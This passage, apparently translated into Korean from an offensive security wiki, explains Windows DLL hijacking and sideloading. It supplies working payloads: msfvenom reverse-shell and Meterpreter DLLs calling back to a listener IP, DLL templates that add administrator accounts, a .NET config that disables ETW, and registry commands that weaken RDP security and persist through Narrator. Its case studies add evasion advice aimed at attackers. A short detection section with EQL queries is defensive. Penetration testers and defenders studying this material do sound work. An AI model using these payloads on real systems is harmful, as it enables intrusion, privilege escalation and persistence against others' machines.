    NTSTATUS st = pRtlCreateProcessParametersEx(&pp, &uImage, &uDllPath, &uCurDir, &uCmd,
                                                NULL, NULL, NULL, NULL, NULL, 0);
    if (st < 0) return 1;

    RTL_USER_PROCESS_INFORMATION pi = {0};
    st = pRtlCreateUserProcess(&uImage, 0, pp, NULL, NULL, NULL, FALSE, NULL, NULL, &pi);
    if (st < 0) return 1;

    // Resume main thread etc. if created suspended (not shown here)
    return 0;
}
```

</details>

실제 사용 예
- 필요한 함수를 내보내거나 실제 DLL에 프록시하는 악성 xmllite.dll을 DllPath 디렉터리에 배치합니다.
- 위 기술을 사용해 xmllite.dll을 이름으로 조회하는 것으로 알려진 서명된 바이너리를 실행합니다. 로더는 지정된 DllPath를 통해 가져오기 항목을 확인하고 DLL을 사이드로드합니다.

이 기술은 실제 환경에서 다단계 사이드로딩 체인을 구현하는 데 사용된 사례가 관찰되었습니다. 초기 실행 프로그램이 도우미 DLL을 드롭하고, 이 DLL이 사용자 지정 DllPath를 사용해 하이재킹 가능한 Microsoft 서명 바이너리를 실행함으로써 스테이징 디렉터리에서 공격자의 DLL을 강제로 로드합니다.<sup>[[6]](#references)</sup>


### <span class="translation-source-anchor" id="net-appdomainmanager-hijacking-via-execonfig"></span>`.exe.config`를 통한 .NET AppDomainManager 하이재킹

**.NET Framework** 대상에서는 애플리케이션과 인접한 **`.exe.config`** 파일을 악용하면 메모리를 패치하지 않고도 **`Main()`** 호출 전에 사이드로딩할 수 있습니다. 공격자는 Win32 DLL 검색 순서에만 의존하는 대신, 정상적인 .NET EXE와 악성 구성 파일 및 하나 이상의 공격자 제어 어셈블리를 나란히 배치합니다.

체인 작동 방식:<sup>[[15]](#references)[[22]](#references)</sup>
1. 호스트 EXE가 시작되고 **CLR이 `<exe>.config`을(를) 읽습니다**.
2. 구성에서 **`<appDomainManagerAssembly>`** 및 **`<appDomainManagerType>`** 을(를) 설정하여 런타임이 공격자가 제어하는 `AppDomainManager`를 인스턴스화하도록 합니다.
3. 악성 관리자는 신뢰할 수 있는 호스트 프로세스 내에서 **`Main()` 이전에 실행**됩니다.
4. 동일한 구성으로 CLR이 로컬 어셈블리(예: `InitInstall.dll`, `Updater.dll`, `uevmonitor.dll`)를 먼저 확인하도록 강제하고, 인라인 패치 없이 런타임 검증/원격 측정을 약화할 수도 있습니다.

캠페인에서 관찰되는 패턴(지시문/CLR 버전에 따라 정확한 중첩 방식은 달라질 수 있음):

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="Updater" />
    <appDomainManagerType value="MyAppDomainManager" />
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
  <startup>
    <requiredRuntime version="v4.0.30319" safemode="true" />
  </startup>
</configuration>
```

이 방식이 유용한 이유:
- **`<probing privatePath="."/>`** 은(는) 어셈블리 확인을 애플리케이션 디렉터리에서 수행하게 해 해당 폴더를 예측 가능한 사이드로딩 지점으로 만듭니다.<sup>[[18]](#references)</sup>
- **`<appDomainManagerAssembly>` + `<appDomainManagerType>`** 은(는) CLR 초기화 중, 정상적인 앱 로직이 실행되기 전에 공격자 코드로 실행을 넘깁니다.<sup>[[16]](#references)[[17]](#references)</sup>
- **`<bypassTrustedAppStrongNames enabled="true"/>`** 을(를) 사용하면 완전 신뢰 앱이 강력한 이름 검증 오류 없이 서명되지 않았거나 변조된 어셈블리를 로드할 수 있습니다.<sup>[[19]](#references)</sup>
- **`<publisherPolicy apply="no"/>`** 은(는) 게시자 정책에 따라 최신 어셈블리로 리디렉션되는 것을 방지합니다.<sup>[[20]](#references)</sup>
- **`<requiredRuntime ... safemode="true"/>`** 은(는) 런타임 선택의 결정성을 높입니다.<sup>[[21]](#references)</sup>
- **`<etwEnable enabled="false"/>`** 은(는) 특히 주목할 만합니다. 임플란트가 메모리에서 `EtwEventWrite`를 패치하는 대신 구성에 따라 **CLR 자체가 ETW 가시성을 비활성화**하기 때문입니다.

최근 캠페인에서 관찰된 작전 패턴:
- 1단계: `setup.exe`, `setup.exe.config` 및 로컬 어셈블리를 배치합니다.
- 2단계: 해당 파일을 그럴듯한 **AppData 업데이트** 폴더에 복사하고, 호스트 이름을 `update.exe`와 같은 이름으로 바꾼 다음 **예약된 작업**을 통해 다시 실행합니다.
- 3단계: 최종 RAT DLL/내보내기를 로드하기 전에 실행 컨텍스트(예: 작업 스케줄러에서 예상되는 부모 프로세스 `svchost.exe`)를 확인합니다.

탐지 아이디어:
- 사용자가 쓸 수 있는 위치에서 의심스러운 인접 **`.config`** 파일과 함께 실행되는 서명된 또는 그 밖의 정상적인 **.NET 실행 파일** .
- 다음 항목을 포함하는 `.config` 파일: **`appDomainManagerAssembly`**, **`appDomainManagerType`**, **`probing privatePath="."`**, **`bypassTrustedAppStrongNames`** 또는 **`etwEnable enabled="false"`**.
- **`%LOCALAPPDATA%`** 또는 앱별 `\bin\update\` 디렉터리에서 이름이 변경된 업데이트 바이너리를 다시 실행하는 예약된 작업.
- 예약된 작업이 신뢰할 수 있는 .NET 호스트를 실행하고, 해당 호스트가 자신의 디렉터리에서 비공급업체 어셈블리를 즉시 로드하는 부모/자식 프로세스 체인.

#### <span class="translation-source-anchor" id="exceptions-on-dll-search-order-from-windows-docs"></span>Windows 문서의 DLL 검색 순서 관련 예외

표준 DLL 검색 순서에 대한 일부 예외는 Windows 문서에 설명되어 있습니다:

- **메모리에 이미 로드된 DLL과 이름이 같은 DLL**을 발견하면 시스템은 일반적인 검색을 건너뜁니다. 대신 리디렉션과 매니페스트를 확인한 뒤, 메모리에 이미 있는 DLL을 기본값으로 사용합니다. **이 경우 시스템은 DLL을 검색하지 않습니다**.
- 현재 Windows 버전의 **알려진 DLL**로 인식되는 경우, 시스템은 해당 알려진 DLL 버전과 그 종속 DLL을 사용하며 **검색 과정을 생략합니다**. 레지스트리 키 **HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs** 에는 이러한 알려진 DLL 목록이 저장되어 있습니다.
- **DLL에 종속성이 있는 경우**, 처음 DLL을 전체 경로로 식별했는지와 관계없이 종속 DLL은 **모듈 이름**만 지정된 것처럼 검색됩니다.

### <span class="translation-source-anchor" id="escalating-privileges"></span>권한 상승

**요구 사항**:

- **서로 다른 권한**으로 실행 중이거나 실행될 프로세스(수평 또는 측면 이동)를 찾습니다. 해당 프로세스에는 **DLL이 누락되어 있어야** 합니다.
- **쓰기 권한**이 있어야 합니다. **DLL**을 **검색할** **디렉터리**가 대상입니다. 이 위치는 실행 파일이 있는 디렉터리이거나 시스템 경로에 포함된 디렉터리일 수 있습니다.

이러한 전제 조건은 기본 환경에서는 흔치 않습니다. 권한이 높은 실행 파일에는 대개 누락된 DLL 종속성이 없으며, 일반 사용자는 보통 시스템 검색 경로 디렉터리에 쓸 수 없습니다. 하지만 잘못 구성된 환경에서는 두 조건이 모두 충족될 수 있습니다.\
요구 사항이 충족되면 [UACME](https://github.com/hfiref0x/UACME) 프로젝트를 확인하세요. 주요 목적은 UAC 우회이지만, 특정 Windows 버전에서 사용할 수 있는 DLL 하이재킹 PoC가 포함되어 있으며, 이를 찾은 쓰기 가능한 디렉터리에 맞게 조정할 수 있는 경우가 많습니다.

다음 명령으로 **폴더의 권한을 확인**할 수 있습니다:<sup>[[5]](#references)</sup>

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

또한 다음과 같이 **PATH에 있는 모든 폴더의 권한을 확인**할 수 있습니다:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

다음 명령으로 실행 파일의 가져오기 항목과 DLL의 내보내기 항목도 확인할 수 있습니다:

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

**DLL 하이재킹을 악용해 권한을 상승**시키는 방법에 관한 전체 가이드는 **System Path 폴더**에 쓸 수 있는 권한이 있는 경우 다음을 확인하세요:


{{#ref}}
writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

### <span class="translation-source-anchor" id="automated-tools"></span>자동화 도구

[**Winpeas** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)는 시스템 PATH 내의 폴더에 쓰기 권한이 있는지 확인합니다.\
이 취약점을 찾는 데 유용한 다른 자동화 도구로는 **PowerSploit 함수**인 _Find-ProcessDLLHijack_, _Find-PathDLLHijack_ , _Write-HijackDll._ 이 있습니다.

### <span class="translation-source-anchor" id="example"></span>예시

악용 가능한 상황을 찾았다면, 이를 성공적으로 악용하기 위해 가장 중요한 일 중 하나는 **실행 파일이 해당 DLL에서 가져올 모든 함수 이상을 내보내는 DLL을 만드는 것**입니다. 어쨌든 DLL 하이재킹은 [무결성 수준을 Medium에서 High로 올리거나 **(UAC 우회)**](../../authentication-credentials-uac-and-efs/index.html#uac), 또는[ **High 무결성 수준에서 SYSTEM으로 올리는 데**](../index.html#from-high-integrity-to-system) 유용하다는 점을 알아두세요. 유효한 DLL을 만드는 방법의 예는 **유효한 DLL을 만드는 방법**을 실행을 위한 DLL 하이재킹에 초점을 맞춘 이 DLL 하이재킹 연구에서 확인할 수 있습니다: [**https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows**](https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows).\
또한 **다음 섹션**에서는 **기본 DLL 코드**를 확인할 수 있습니다. 이 코드는 **템플릿**으로 사용하거나, 필수가 아닌 함수도 내보내는 **DLL**을 만드는 데 유용할 수 있습니다.

## <span class="translation-source-anchor" id="creating-and-compiling-dlls"></span>**DLL 만들기 및 컴파일**

### <span class="translation-source-anchor" id="dll-proxifying"></span>**DLL 프록시화**

기본적으로 **DLL 프록시**는 **로드될 때 악성 코드를 실행**하면서도 **내보내고** **작동할** 수 있는 DLL입니다. 예상된**대로** **실제 라이브러리로 모든 호출을 전달**하여 작동합니다.

[**DLLirant**](https://github.com/redteamsocietegenerale/DLLirant) 또는 [**Spartacus**](https://github.com/Accenture/Spartacus) 도구를 사용하면 **실행 파일을 지정하고 라이브러리를 선택**하여 프록시화할 수 있으며, **프록시 DLL을 생성**하거나 **DLL을 지정**하고 **프록시 DLL을 생성**할 수 있습니다.

### <span class="translation-source-anchor" id="meterpreter"></span>**미터프리터**

**리버스 셸 얻기(x64):**

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Meterpreter 얻기(x86):**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**사용자 만들기(x86, x64 버전은 확인하지 못함):**

```bash
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
```

### <span class="translation-source-anchor" id="your-own"></span>직접 만든 코드

대부분의 경우 컴파일하는 DLL은 **피해자 프로세스에서 가져오는 모든 함수를 내보내야** 합니다. 필요한 내보내기가 누락되면 바이너리에서 해당 함수를 확인할 수 없어 익스플로잇이 실패합니다.

<details>
<summary>C DLL 템플릿(Win10)</summary>

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

</details>

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

<details>
<summary>사용자 생성 기능이 있는 C++ DLL 예제</summary>

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include <windows.h>

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

</details>

<details>
<summary>스레드 진입점이 있는 대체 C DLL</summary>

```c
//Another possible DLL
// i686-w64-mingw32-gcc windows_dll.c -shared -lws2_32 -o output.dll

#include<windows.h>
#include<stdlib.h>
#include<stdio.h>

void Entry (){ //Default function that is executed when the DLL is loaded
    system("cmd");
}

BOOL APIENTRY DllMain (HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call){
        case DLL_PROCESS_ATTACH:
            CreateThread(0,0, (LPTHREAD_START_ROUTINE)Entry,0,0,0);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DEATCH:
            break;
    }
    return TRUE;
}
```

</details>

### <span class="translation-source-anchor" id="nativeaot-dll-with-export-triggered-initialization"></span>내보내기 함수 호출 시 초기화되는 NativeAOT DLL

독립 실행형 **.NET NativeAOT 공유 라이브러리**를 명시적인 `DllMain`을 구현하지 않고도 심어 둔 네이티브 DLL로 사용할 수 있습니다. `[UnmanagedCallersOnly(EntryPoint = "...")]`를 사용해 정적 C# 메서드를 내보내세요. 네이티브 호스트가 컴파일러에서 생성한 진입점 중 하나를 호출하면 NativeAOT가 모듈을 초기화하고, 내보낸 C# 코드 본문이 실행되기 전에 `[ModuleInitializer]` 메서드가 실행됩니다. 출력을 실행하는 데 .NET 런타임을 별도로 설치할 필요가 없습니다.<sup>[[26]](#references)[[27]](#references)[[28]](#references)[[29]](#references)</sup>

DLL에는 여전히 선택한 호스트가 실제로 호출하는 **내보내기 이름과 ABI 호환 시그니처**가 필요합니다. 초기화를 트리거하는 데는 최소한의 스텁만으로 충분할 수 있지만, 내보내기가 누락되면 로드가 실패할 수 있고 시그니처가 잘못되면 호출 과정에서 데이터가 손상될 수 있습니다. 호스트의 가져오기 항목을 열거하고, 출력을 호스트에서 예상하는 종속성 이름으로 바꾸기 전에 `dumpbin /exports payload.dll`로 결과를 검증하세요.<sup>[[26]](#references)[[28]](#references)</sup>

<details>
<summary>최소 구성 NativeAOT 내보내기 DLL</summary>

```csharp
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

internal static class Bootstrap
{
    [ModuleInitializer]
    internal static void Start()
    {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "nativeaot-sideload.txt"),
                          Environment.ProcessPath ?? "loaded");
    }
}

public static class Exports
{
    [UnmanagedCallersOnly(EntryPoint = "LoadLibraryShim")]
    public static nint LoadLibraryShim() => 0;
}
```

</details>

프로젝트를 자체 포함형 Windows 네이티브 공유 라이브러리로 구성합니다:<sup>[[26]](#references)[[27]](#references)</sup>

```xml
<PropertyGroup>
  <TargetFramework>net7.0</TargetFramework>
  <PublishAot>true</PublishAot>
  <NativeLib>Shared</NativeLib>
  <SelfContained>true</SelfContained>
  <RuntimeIdentifier>win-x64</RuntimeIdentifier>
</PropertyGroup>
```

```powershell
dotnet publish .\SideloadPoc.csproj -c Release -r win-x64
dumpbin /exports .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll
Copy-Item .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll .\<expected-name>.dll
```

이름을 바꾼 DLL을 복사한 취약한 실행 파일 옆에 두고, 호환되는 내보내기 함수를 호출하는 코드 경로를 통해 호스트를 시작합니다. 이 초기화 방식은 복잡한 작업을 `DllMain`에 직접 배치하지 않게 해 주지만, 사이드로딩의 전제 조건은 달라지지 않습니다. 로더가 이름으로 종속성을 확인하고 애플리케이션 디렉터리를 선택해야 하며, KnownDLLs, 이미 로드된 모듈, SxS 리디렉션 또는 제한된 `LOAD_LIBRARY_SEARCH_*` 플래그를 통해 해당 종속성을 먼저 찾지 않아야 합니다.<sup>[[26]](#references)[[30]](#references)</sup>

일반적인 네이티브 템플릿은 [Windows C 페이로드](../windows-c-payloads.md)를 참조하세요. 사이드로딩된 1단계 페이로드는 이후 [프로세스 할로잉](../../../reversing/common-api-used-in-malware.md#process-hollowing-aka-runpe)을 수행할 수 있지만, 이는 DLL 확인 과정의 일부가 아니라 별도의 인젝션 기법입니다.

## <span class="translation-source-anchor" id="detection-dll-masquerading-library-loads"></span>탐지: DLL 가장 라이브러리 로드

Elastic Defend 9.5.0은 로드된 파일이 Microsoft 서명 파일이 아니고 파일 이름이 Elastic의 캐시된 Windows/시스템 DLL 이름 목록과 일치하는 경우, 라이브러리 로드 이벤트에 `dll.Ext.defense_evasions: "DLL Hijack: Masquerading"`을 추가합니다. 이렇게 하면 파일 이름 목록, 시스템 위치 및 서명 분석을 엔드포인트 센서에서 처리하므로 핵심 EQL을 다음과 같이 줄일 수 있습니다:<sup>[[26]](#references)</sup>

```text
library where host.os.type == "windows" and event.action == "load" and
  dll.Ext.defense_evasions : "DLL Hijack: Masquerading"
```

이 보강 정보를 그 자체로 확증으로 간주하지 말고, 유용한 후속 조사 단서로 활용하세요. 서명된 호스트가 자체 **사용자 쓰기 가능** 디렉터리에서 DLL을 로드하고, 해당 DLL이 서명되지 않았거나 신뢰할 수 없으며, `dll.Ext.relative_file_creation_time`을 통해 로드 직전에 생성된 것으로 확인되면 신뢰도가 높아집니다. 제외 범위는 정확한 게시자 + 호스트 프로세스 + 설치 경로로 한정하세요. 정상적인 설치 프로그램과 애플리케이션도 시스템 DLL과 비슷한 이름의 비공개 라이브러리를 포함할 수 있으므로, 이름이 겹치는 DLL을 전역적으로 제외하지 마세요.<sup>[[26]](#references)</sup>

이 보강 정보가 없는 센서에서는 이름이 겹치는 DLL을 비시스템 로드 경로, Microsoft 서명이 없거나 신뢰할 수 없는 상태, 짧은 파일 생성-로드 간격과 연관 지어 동작을 근사적으로 탐지합니다. 이를 위해서는 DLL 이름 목록을 유지 관리하고 `%SystemRoot%\\System32`, `SysWOW64`, `WinSxS` 및 기타 승인된 배포 경로에 대한 제한적인 제외 설정이 필요합니다.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="case-study-narrator-onecore-tts-localization-dll-hijack-accessibilityats"></span>사례 연구: Narrator OneCore TTS 현지화 DLL 하이재킹(접근성/보조 기술)

Windows Narrator.exe는 시작 시 예측 가능한 언어별 현지화 DLL을 계속 검색하며, 이 DLL을 하이재킹하면 임의 코드 실행 및 지속성을 확보할 수 있습니다.<sup>[[7]](#references)</sup>

주요 사실
- 검색 경로(현재 빌드): `%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll` (EN-US).
- 레거시 경로(이전 빌드): `%windir%\System32\speech\engine\tts\msttslocenus.dll`.
- OneCore 경로에 공격자가 제어하는 쓰기 가능한 DLL이 있으면 해당 DLL이 로드되고 `DllMain(DLL_PROCESS_ATTACH)`가 실행됩니다. 내보내기 함수는 필요하지 않습니다.

Procmon으로 확인
- 필터: `Process Name is Narrator.exe` 및 `Operation is Load Image` 또는 `CreateFile`.
- Narrator를 시작하고 위 경로를 로드하려는 시도를 확인합니다.

최소 DLL
```c
// Build as msttsloc_onecoreenus.dll and place in the OneCore TTS path
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    // Optional OPSEC: DisableThreadLibraryCalls(h);
    // Suspend/quiet Narrator main thread, then run payload
    // (see PoC for implementation details)
  }
  return TRUE;
}
```

OPSEC 침묵
- 단순한 하이재킹은 UI에서 음성 안내나 강조 표시를 실행합니다. 조용히 실행하려면 연결 시 내레이터 스레드를 열거하고, 주 스레드를 열어(`OpenThread(THREAD_SUSPEND_RESUME)`) `SuspendThread`로 일시 중단한 다음 자체 스레드에서 계속 진행합니다. 전체 코드는 PoC를 참조하세요.<sup>[[8]](#references)</sup>

접근성 구성으로 트리거 및 지속성 확보
- 사용자 컨텍스트(HKCU): `reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Winlogon/SYSTEM(HKLM): `reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- 위와 같이 설정하면 내레이터를 시작할 때 심어 둔 DLL이 로드됩니다. 보안 데스크톱(로그온 화면)에서 CTRL+WIN+ENTER를 눌러 내레이터를 시작하면 DLL이 보안 데스크톱에서 SYSTEM 권한으로 실행됩니다.

RDP를 통한 SYSTEM 권한 실행(측면 이동)
- 클래식 RDP 보안 계층 허용: `reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d 0 /f`
- 호스트에 RDP로 연결하고 로그온 화면에서 CTRL+WIN+ENTER를 눌러 내레이터를 실행합니다. DLL이 보안 데스크톱에서 SYSTEM 권한으로 실행됩니다.
- RDP 세션이 종료되면 실행이 중단되므로 신속하게 주입하거나 마이그레이션하세요.

자체 접근성 도구 사용(BYOA)
- 기본 제공 접근성 도구(AT)의 레지스트리 항목(예: CursorIndicator)을 복제하고, 임의의 바이너리/DLL을 가리키도록 수정한 뒤 가져온 다음 `configuration`을 해당 AT 이름으로 설정할 수 있습니다. 이를 통해 접근성 프레임워크에서 임의 코드를 실행할 수 있습니다.

참고
- `%windir%\System32`에 쓰거나 HKLM 값을 변경하려면 관리자 권한이 필요합니다.
- 모든 페이로드 로직을 `DLL_PROCESS_ATTACH`에 넣을 수 있으며, 내보내기는 필요하지 않습니다.

## <span class="translation-source-anchor" id="case-study-cve-2025-1729---privilege-escalation-using-tpqmassistantexe"></span>사례 연구: CVE-2025-1729 - TPQMAssistant.exe를 이용한 권한 상승

이 사례는 Lenovo의 TrackPoint Quick Menu(`TPQMAssistant.exe`)에서 발생한 **팬텀 DLL 하이재킹**을 보여 줍니다. 이 취약점은 **CVE-2025-1729**로 추적됩니다.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="vulnerability-details"></span>취약점 세부 정보

- **구성 요소**: `TPQMAssistant.exe`는 `C:\ProgramData\Lenovo\TPQM\Assistant\`에 있습니다.
- **예약된 작업**: `Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask` 매일 오전 9시 30분에 로그온한 사용자의 컨텍스트로 실행됩니다.
- **디렉터리 권한**: `CREATOR OWNER`가 쓰기 권한을 가지므로 로컬 사용자가 임의 파일을 저장할 수 있습니다.
- **DLL 검색 동작**: 먼저 작업 디렉터리에서 `hostfxr.dll`을 로드하려고 시도하며, 파일이 없으면 "NAME NOT FOUND"를 기록합니다. 이는 로컬 디렉터리를 우선 검색한다는 뜻입니다.

### <span class="translation-source-anchor" id="exploit-implementation"></span>익스플로잇 구현

공격자는 같은 디렉터리에 악성 `hostfxr.dll` 스텁을 배치해 DLL 누락을 악용하고 사용자 컨텍스트에서 코드를 실행할 수 있습니다.

```c
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload: display a message box (proof-of-concept)
        MessageBoxA(NULL, "DLL Hijacked!", "TPQM", MB_OK);
    }
    return TRUE;
}
```

### <span class="translation-source-anchor" id="attack-flow"></span>공격 흐름

1. 일반 사용자 권한으로 `hostfxr.dll`을 `C:\ProgramData\Lenovo\TPQM\Assistant\`에 넣습니다.
2. 예약된 작업이 현재 사용자의 컨텍스트에서 오전 9시 30분에 실행될 때까지 기다립니다.
3. 작업이 실행될 때 관리자가 로그인되어 있으면 악성 DLL이 중간 무결성 수준으로 관리자 세션에서 실행됩니다.
4. 일반적인 UAC 우회 기법을 연계해 중간 무결성 수준에서 SYSTEM 권한으로 상승합니다.

## <span class="translation-source-anchor" id="case-study-msi-customaction-dropper--dll-side-loading-via-signed-host-wsc_proxyexe"></span>사례 연구: MSI CustomAction 드로퍼 + 서명된 호스트(wsc_proxy.exe)를 통한 DLL 사이드로딩

위협 행위자는 신뢰할 수 있는 서명된 프로세스에서 페이로드를 실행하기 위해 MSI 기반 드로퍼와 DLL 사이드로딩을 자주 결합합니다.<sup>[[10]](#references)</sup>

공격 흐름 개요
- 사용자가 MSI를 다운로드합니다. GUI 설치 중 CustomAction이 백그라운드에서 실행되어(예: LaunchApplication 또는 VBScript 작업) 내장 리소스에서 다음 단계를 복원합니다.
- 드로퍼는 정상 서명된 EXE와 악성 DLL을 같은 디렉터리에 기록합니다(예시 조합: Avast 서명 wsc_proxy.exe + 공격자가 제어하는 wsc.dll).
- 서명된 EXE가 시작되면 Windows DLL 검색 순서에 따라 작업 디렉터리의 wsc.dll이 먼저 로드되어 서명된 상위 프로세스 아래에서 공격자 코드를 실행합니다(ATT&CK T1574.001).

MSI 분석(확인할 항목)
- CustomAction 테이블:
  - 실행 파일이나 VBScript를 실행하는 항목을 찾습니다. 의심스러운 패턴의 예: LaunchApplication이 내장 파일을 백그라운드에서 실행하는 경우.
  - Orca(Microsoft Orca.exe)에서 CustomAction, InstallExecuteSequence 및 Binary 테이블을 확인합니다.
- MSI CAB에 포함되거나 분할된 페이로드:
  - 관리자 권한으로 추출: msiexec /a package.msi /qb TARGETDIR=C:\out
  - 또는 lessmsi를 사용합니다: lessmsi x package.msi C:\out
  - VBScript CustomAction이 연결하고 복호화하는 여러 개의 작은 조각을 찾습니다. 일반적인 흐름:

```vb
' VBScript CustomAction (high level)
' 1) Read multiple fragment files from the embedded CAB (e.g., f0.bin, f1.bin, ...)
' 2) Concatenate with ADODB.Stream or FileSystemObject
' 3) Decrypt using a hardcoded password/key
' 4) Write reconstructed PE(s) to disk (e.g., wsc_proxy.exe and wsc.dll)
```

wsc_proxy.exe를 이용한 실제 사이드로딩
- 다음 두 파일을 같은 폴더에 넣습니다:
  - wsc_proxy.exe: 정상 서명된 호스트(Avast)입니다. 이 프로세스는 해당 디렉터리에서 이름으로 wsc.dll을 로드하려고 합니다.
  - wsc.dll: 공격자 DLL입니다. 특정 내보내기 함수가 필요하지 않다면 DllMain만으로 충분할 수 있습니다. 그렇지 않으면 프록시 DLL을 빌드하고, 페이로드를 DllMain에서 실행하면서 필요한 내보내기 함수를 정품 라이브러리로 전달합니다.
- 최소한의 DLL 페이로드 빌드:

```c
// x64: x86_64-w64-mingw32-gcc payload.c -shared -o wsc.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    WinExec("cmd.exe /c whoami > %TEMP%\\wsc_sideload.txt", SW_HIDE);
  }
  return TRUE;
}
```

- 내보내기 함수가 필요한 경우, 프록시 프레임워크(예: DLLirant/Spartacus)를 사용해 페이로드도 실행하는 포워딩 DLL을 생성합니다.

- 이 기법은 호스트 바이너리가 DLL 이름을 확인하는 방식에 의존합니다. 호스트가 절대 경로 또는 안전한 로드 플래그(예: LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories)를 사용하면 하이재킹이 실패할 수 있습니다.
- KnownDLLs, SxS 및 전달된 내보내기는 우선순위에 영향을 줄 수 있으므로 호스트 바이너리와 내보내기 집합을 선택할 때 고려해야 합니다.

## <span class="translation-source-anchor" id="signed-triads--encrypted-payloads-shadowpad-case-study"></span>서명된 삼중 파일 구성 + 암호화된 페이로드(ShadowPad 사례 연구)

Check Point는 Ink Dragon이 핵심 페이로드를 디스크에서 암호화된 상태로 유지하면서 정상 소프트웨어에 섞여 들도록 **세 파일로 이루어진 삼중 구성**을 사용해 ShadowPad를 배포하는 방식을 설명했습니다.<sup>[[12]](#references)</sup>

1. **서명된 호스트 EXE** – AMD, Realtek, NVIDIA 등의 공급업체가 악용됩니다(`vncutil64.exe`, `ApplicationLogs.exe`, `msedge_proxyLog.exe`). 공격자는 실행 파일의 이름을 Windows 바이너리처럼 보이도록 바꾸지만(예: `conhost.exe`), Authenticode 서명은 유효하게 유지됩니다.
2. **악성 로더 DLL** – 예상되는 이름(`vncutil64loc.dll`, `atiadlxy.dll`, `msedge_proxyLogLOC.dll`)으로 EXE와 같은 위치에 생성됩니다. 이 DLL은 보통 ScatterBrain 프레임워크로 난독화된 MFC 바이너리이며, 암호화된 블롭을 찾아 복호화한 다음 ShadowPad를 리플렉티브 방식으로 매핑하는 것만 수행합니다.
3. **암호화된 페이로드 블롭** – 대개 같은 디렉터리에 `<name>.tmp`로 저장됩니다. 복호화된 페이로드를 메모리 매핑한 뒤 로더는 TMP 파일을 삭제해 포렌식 증거를 없앱니다.

공격 기법 참고:

* 서명된 EXE의 이름을 바꾸면서 PE 헤더의 원래 `OriginalFileName`은 그대로 두면 Windows 바이너리인 것처럼 가장하면서도 공급업체 서명을 유지할 수 있습니다. 따라서 Ink Dragon의 방식처럼 실제로는 AMD/NVIDIA 유틸리티인 `conhost.exe` 형태의 바이너리를 생성하는 사례를 참고하세요.
* 실행 파일은 신뢰된 상태로 남으므로 대부분의 허용 목록 제어는 악성 DLL이 실행 파일과 나란히 위치하는지만 확인하면 됩니다. 로더 DLL을 맞춤화하는 데 집중하세요. 서명된 상위 프로세스는 대개 수정 없이 실행할 수 있습니다.
